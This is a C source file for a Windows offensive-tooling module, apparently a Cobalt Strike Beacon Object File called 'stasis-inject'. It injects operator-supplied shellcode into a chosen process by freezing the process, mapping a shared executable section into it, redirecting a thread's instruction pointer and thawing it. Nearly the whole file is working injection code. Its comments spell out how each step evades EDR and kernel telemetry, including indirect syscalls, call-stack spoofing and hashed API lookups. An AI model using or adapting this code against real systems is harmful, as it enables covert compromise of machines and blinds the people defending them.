/*
 * stasis-inject -- Process state-change freeze + shared-section shellcode
 *                  injection with thread context hijack.
 *
 * Novel primitive chain discovered through original reverse engineering on
 * Windows 11 Pro Build 29716 (ntoskrnl.exe, BN MCP):
 *
 *   1. NtCreateProcessStateChange / NtChangeProcessState (action=0 freeze,
 *      action=1 thaw) -- Win11+ undocumented state-change object for
 *      atomic process freeze.  Kernel path: PsFreezeProcess ->
 *      KeFreezeProcess -> KiFreezeSingleThread -> KiSuspendThread.
 *      This path uses the RAW SCHEDULER primitive (KiSuspendThread)
 *      instead of the Ps-layer wrapper (PspSuspendThread) that generates
 *      per-thread ETW-TI events.  Result: N+1 events reduced to 1.
 *
 *   2. THREATINT_FREEZE_PROCESS (type=2) vs THREATINT_SUSPEND_PROCESS
 *      (type=0) -- different ETW-TI event type IDs.  EDR correlation
 *      rules targeting suspend events (commonly monitored for injection)
 *      do not match freeze events (legitimate Modern Standby use).
 *
 *   3. Pagefile-backed shared section with RW local / RX remote views.
 *      Strict W^X: no page is ever simultaneously writable + executable.
 *      Avoids ALLOCVM_REMOTE, WRITEVM_REMOTE, PROTECTEXECVM ETW-TI.
 *
 *   4. Thread context hijack while frozen -- redirect a target thread's
 *      RIP to the section-mapped shellcode, then thaw.  The frozen thread
 *      resumes execution at the shellcode address.
 *
 * Call path proof (bn_call_paths, 691-expansion complete search):
 *   PsSuspendProcess -> PspSuspendThread -> EtwTiLogSuspendResumeThread:
 *     2-hop direct path EXISTS (per-thread events generated)
 *   PsFreezeProcess -> EtwTiLogSuspendResumeThread:
 *     NO PATH (zero per-thread events)
 *
 * Args (operator):
 *   1. int:    target PID
 *   2. binary: shellcode bytes
 *
 * x64 only.  Windows 11+ only (state-change APIs absent on Win10).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BOF_CID;

typedef struct {
    ULONG  Length;
    HANDLE RootDirectory;
    PVOID  ObjectName;
    ULONG  Attributes;
    PVOID  SecurityDescriptor;
    PVOID  SecurityQualityOfService;
} BOF_OA;

/* ======================================================================
 * Constants
 * ====================================================================== */

#ifndef SEC_COMMIT
#define SEC_COMMIT 0x08000000u
#endif

/* NtChangeProcessState action codes (from RE of ntoskrnl) */
#define PROCESS_STATE_FREEZE  0u
#define PROCESS_STATE_THAW    1u

/* Minimum section access for local RW + remote RX views */
#define BOF_SECTION_RWX  (0x0002u | 0x0004u | 0x0008u)  /* MAP_WRITE|MAP_READ|MAP_EXECUTE */

/* Process access mask: SET_INFORMATION(0x200) for state-change creation,
 * SUSPEND_RESUME(0x800) for freeze/thaw, VM_OPERATION(0x008) for section
 * map, QUERY_INFORMATION(0x400) for NtGetNextThread. */
#define BOF_PROC_ACCESS  0x0E08u

/* Thread access: GET_CONTEXT(0x0008) + SET_CONTEXT(0x0010) */
#define BOF_THREAD_ACCESS 0x0018u

/* ViewUnmap: view is not inherited by child processes */
#define BOF_VIEW_UNMAP  2

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtOpenProcess              0x5003c058u
#define H_NtCreateProcessStateChange 0xb9081101u
#define H_NtChangeProcessState       0x3dfa69edu
#define H_NtGetNextThread            0x8f8000feu
#define H_NtGetContextThread         0x9e0e1a44u
#define H_NtSetContextThread         0x308be0d0u

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    int         pid;
    char       *sc       = NULL;    /* shellcode bytes                  */
    int         scLen    = 0;

    PVOID       ntdll    = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_op;              /* NtOpenProcess                    */
    SC_ENTRY    sc_csc;             /* NtCreateProcessStateChange       */
    SC_ENTRY    sc_cps;             /* NtChangeProcessState             */
    SC_ENTRY    sc_cs;              /* NtCreateSection                  */
    SC_ENTRY    sc_mv;              /* NtMapViewOfSection               */
    SC_ENTRY    sc_uv;              /* NtUnmapViewOfSection             */
    SC_ENTRY    sc_cl;              /* NtClose                          */
    SC_ENTRY    sc_gnt;             /* NtGetNextThread                  */
    SC_ENTRY    sc_gc;              /* NtGetContextThread               */
    SC_ENTRY    sc_sct;             /* NtSetContextThread               */

    HANDLE      hProc    = NULL;
    HANDLE      hSC      = NULL;    /* state-change object              */
    HANDLE      hSec     = NULL;    /* pagefile-backed section          */
    HANDLE      hThread  = NULL;
    PVOID       local    = NULL;    /* local RW section view            */
    PVOID       remote   = NULL;    /* remote RX section view           */
    SIZE_T      viewSz   = 0;
    LARGE_INTEGER secSz;
    NTSTATUS    st;
    int         frozen   = 0;       /* track freeze state for cleanup   */

    BOF_CID     cid;
    BOF_OA      oa;

    __attribute__((aligned(16))) CONTEXT ctx;

    /* ---- Null-args guard (COFFLoader passes go(NULL,0) with no args) - */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    pid   = BeaconDataInt(&parser);
    sc    = BeaconDataExtract(&parser, &scLen);

    if (!sc || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }
    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenProcess,              &sc_op)  ||
        !sc_resolve(ntdll, H_NtCreateProcessStateChange, &sc_csc) ||
        !sc_resolve(ntdll, H_NtChangeProcessState,       &sc_cps) ||
        !sc_resolve(ntdll, H_NtCreateSection,            &sc_cs)  ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,         &sc_mv)  ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,       &sc_uv)  ||
        !sc_resolve(ntdll, H_NtClose,                    &sc_cl)  ||
        !sc_resolve(ntdll, H_NtGetNextThread,            &sc_gnt) ||
        !sc_resolve(ntdll, H_NtGetContextThread,         &sc_gc)  ||
        !sc_resolve(ntdll, H_NtSetContextThread,         &sc_sct)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ================================================================
     * Step 1: NtOpenProcess
     *
     * Combined mask: PROCESS_SET_INFORMATION | PROCESS_SUSPEND_RESUME |
     * PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION.
     * Minimal per-operation masks are documented above.
     * ================================================================ */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;

    st = ISYSCALL4(&sc_op,
        &hProc,
        BOF_PROC_ACCESS,
        &oa,
        &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ================================================================
     * Step 2: NtCreateProcessStateChange
     *
     * Creates an undocumented state-change object (PspProcessStateChangeType,
     * 0x18 bytes): [0x00]=EPROCESS*, [0x08]=PushLock, [0x10]=FreezeCount.
     * Requires PROCESS_SET_INFORMATION on the process handle.
     * DesiredAccess 1 (bit 0) is the minimum for freeze/thaw operations.
     * ================================================================ */
    st = ISYSCALL5(&sc_csc,
        &hSC,
        1,                                  /* DesiredAccess = 0x01     */
        NULL,                               /* ObjectAttributes         */
        hProc,
        (ULONG64)0);                        /* Reserved = 0             */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 3: NtChangeProcessState -- FREEZE (action=0)
     *
     * Kernel path: PsFreezeProcess -> KeFreezeProcess ->
     * KiFreezeSingleThread -> KiSuspendThread (scheduler primitive).
     * PspSuspendThread is NEVER called -> zero per-thread ETW-TI events.
     * Only THREATINT_FREEZE_PROCESS (type=2) fires at the process level.
     * ================================================================ */
    st = ISYSCALL6(&sc_cps,
        hSC,
        hProc,
        PROCESS_STATE_FREEZE,
        NULL,                               /* ExtendedInfo             */
        (ULONG64)0,                         /* ExtendedInfoLength       */
        (ULONG64)0);                        /* Reserved                 */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }
    frozen = 1;

    /* ================================================================
     * Step 4: NtCreateSection -- pagefile-backed
     *
     * MaximumProtection is PAGE_EXECUTE_READWRITE to permit both a
     * local PAGE_READWRITE view (for writing shellcode) and a remote
     * PAGE_EXECUTE_READ view (for execution).  Individual views are
     * strictly W^X: the local view is RW (never X), the remote view
     * is RX (never W).
     * ================================================================ */
    secSz.QuadPart = (LONGLONG)scLen;
    st = ISYSCALL7(&sc_cs,
        &hSec,
        BOF_SECTION_RWX,
        NULL,                               /* ObjectAttributes         */
        &secSz,
        PAGE_EXECUTE_READWRITE,             /* MaximumProtection        */
        SEC_COMMIT,
        NULL);                              /* FileHandle = NULL (pf)   */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 5: NtMapViewOfSection -- local RW (write shellcode)
     * ================================================================ */
    local   = NULL;
    viewSz  = 0;
    st = ISYSCALL10(&sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess         */
        &local,
        0, 0, NULL,                         /* ZeroBits, CommitSz, Off  */
        &viewSz,
        BOF_VIEW_UNMAP,
        0,                                  /* AllocationType           */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 6: Copy shellcode into local view (pure memory op, zero IRPs)
     * ================================================================ */
    bof_cpy((volatile BYTE *)local, (const BYTE *)sc, (SIZE_T)scLen);

    /* ================================================================
     * Step 7: NtUnmapViewOfSection -- release local RW view
     * ================================================================ */
    st = ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, local);
    local = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 8: NtMapViewOfSection -- remote RX in target
     *
     * ETW-TI: MapViewRemote fires (1 event).  Lower monitoring priority
     * per OPSEC standard.
     * ================================================================ */
    remote  = NULL;
    viewSz  = 0;
    st = ISYSCALL10(&sc_mv,
        hSec,
        hProc,
        &remote,
        0, 0, NULL,                         /* ZeroBits, CommitSz, Off  */
        &viewSz,
        BOF_VIEW_UNMAP,
        0,                                  /* AllocationType           */
        PAGE_EXECUTE_READ);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e8: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 9: NtGetNextThread -- obtain first thread handle
     *
     * Requires PROCESS_QUERY_INFORMATION on the process handle.
     * Returns a thread handle with GET_CONTEXT | SET_CONTEXT access.
     * ================================================================ */
    st = ISYSCALL6(&sc_gnt,
        hProc,
        NULL,                               /* previous = NULL (first)  */
        BOF_THREAD_ACCESS,
        0,                                  /* HandleAttributes         */
        0,                                  /* Flags                    */
        &hThread);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e9: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 10: NtGetContextThread -- save current thread context
     *
     * Thread is frozen (scheduler-suspended), so context is stable.
     * CONTEXT_FULL = CONTROL | INTEGER | FLOATING_POINT.
     * ================================================================ */
    bof_zero((volatile BYTE *)&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_FULL;
    st = ISYSCALL2(&sc_gc, hThread, &ctx);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e10: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 11-12: Redirect RIP to shellcode + NtSetContextThread
     *
     * ETW-TI: SetContextThread fires (1 event).
     * The shellcode is responsible for restoring execution after
     * completion (e.g. via saved RIP in RCX or a trampoline).
     * ================================================================ */
    ctx.Rip = (DWORD64)(ULONG_PTR)remote;
    st = ISYSCALL2(&sc_sct, hThread, &ctx);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e12: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Close thread handle before thaw (minimize handle hold time). */
    ISYSCALL1(&sc_cl, hThread);
    hThread = NULL;

    /* ================================================================
     * Step 13: NtChangeProcessState -- THAW (action=1)
     *
     * Decrements freeze count in state-change object.  When count
     * reaches zero, all threads resume.  Target thread executes
     * shellcode at the modified RIP.
     * ETW-TI: THREATINT_THAW_PROCESS (type=3) fires (1 event).
     * ================================================================ */
    st = ISYSCALL6(&sc_cps,
        hSC,
        hProc,
        PROCESS_STATE_THAW,
        NULL,                               /* ExtendedInfo             */
        (ULONG64)0,                         /* ExtendedInfoLength       */
        (ULONG64)0);                        /* Reserved                 */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e13: 0x%08lx", (unsigned long)st);
        frozen = 0;     /* thaw failed but freeze count was consumed    */
        goto cleanup;
    }
    frozen = 0;

    /* ---- Success ---------------------------------------------------- */
    ISYSCALL1(&sc_cl, hSC);   hSC   = NULL;
    ISYSCALL1(&sc_cl, hSec);  hSec  = NULL;
    ISYSCALL1(&sc_cl, hProc); hProc = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d %p", scLen, remote);
    g_init = 0;
    return;

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (frozen && hSC && hProc) {
        /* Best-effort thaw so target is not left permanently frozen. */
        ISYSCALL6(&sc_cps,
            hSC, hProc, PROCESS_STATE_THAW,
            NULL, (ULONG64)0, (ULONG64)0);
    }
    if (remote && hProc) ISYSCALL2(&sc_uv, hProc, remote);
    if (local)           ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, local);
    if (hThread)         ISYSCALL1(&sc_cl, hThread);
    if (hSec)            ISYSCALL1(&sc_cl, hSec);
    if (hSC)             ISYSCALL1(&sc_cl, hSC);
    if (hProc)           ISYSCALL1(&sc_cl, hProc);
    g_init = 0;

#endif /* _WIN64 */
}
